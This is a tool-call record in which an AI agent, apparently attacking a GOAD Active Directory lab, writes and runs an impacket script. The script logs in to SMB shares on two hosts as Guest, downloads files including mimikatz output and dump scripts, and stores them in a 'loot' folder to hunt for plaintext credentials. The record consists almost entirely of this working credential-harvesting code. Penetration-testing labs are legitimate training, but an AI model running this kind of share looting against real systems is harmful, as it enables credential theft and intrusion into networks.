# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"读取 .22/.23 all 共享中的文本与脚本文件寻找明文凭据","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"mkdir -p /tmp/goad/loot \u0026\u0026 cat \u003e /tmp/goad/readtxt.py \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\nimport io\nfiles22=['arya.txt','p22.txt','sys22.txt','sys_check.txt','mimi_out.txt','test.txt','reg22.txt','proof_write.txt','dump.bat','run_sys.bat','mimidump.ps1','trigger.bat','trigger_sys.bat','trigger_sys_v2.bat','trigger_v23.bat']\nfiles23=['sys23who.txt','proof_write.txt','trigger.bat','trigger_v23.bat','trigger_v23_vag.bat']\nfor ip,share,files in [('192.168.56.22','all',files22),('192.168.56.23','all',files23)]:\n    print('#'*70); print('[READ]', ip, share)\n    c=SMBConnection(ip, ip, sess_port=445, timeout=10); c.login('Guest','')\n    for f in files:\n        try:\n            buf=io.BytesIO(); c.getFile(share, f, buf.write)\n            data=buf.getvalue()\n            try: txt=data.decode('utf-8','replace')\n            except Exception: txt=repr(data[:200])\n            print('--- %s (%d bytes) ---' % (f, len(data)))\n            print(txt[:1200].strip())\n            open('/tmp/goad/loot/%s_%s' % (ip.split('.')[-1], f),'wb').write(data)\n        except Exception as e:\n            print('--- %s ERR %s' % (f, str(e)[:100]))\n    c.logoff()\nPY\npython3 /tmp/goad/readtxt.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":240},"identifier":"read_share_text_files"}
```

